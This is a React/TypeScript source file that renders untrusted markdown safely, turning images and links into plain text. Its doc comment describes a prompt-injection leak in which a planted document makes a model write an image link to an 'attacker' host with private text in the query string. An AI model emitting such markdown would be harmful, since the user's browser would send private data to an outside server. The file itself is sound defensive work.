import type { Components } from "react-markdown";

/**
 * Markdown renderers for text that comes from documents or from answers built on them. Both are
 * untrusted: a planted document can make the model write `![](https://attacker/?q=<private text>)`,
 * and a rendered <img> would send that URL from the user's browser. Images become their alt text
 * and links become plain text, so nothing in the markdown can make the browser load or open a URL.
 * The CSP in next.config.ts (img-src 'self') is the second layer.
 */
export const untrustedMarkdown: Pick<Components, "img" | "a"> = {
  img({ alt }) {
    return alt ? <span className="text-muted">[Image: {alt}]</span> : null;
  },
  a({ children }) {
    return <span className="underline decoration-dotted">{children}</span>;
  },
};
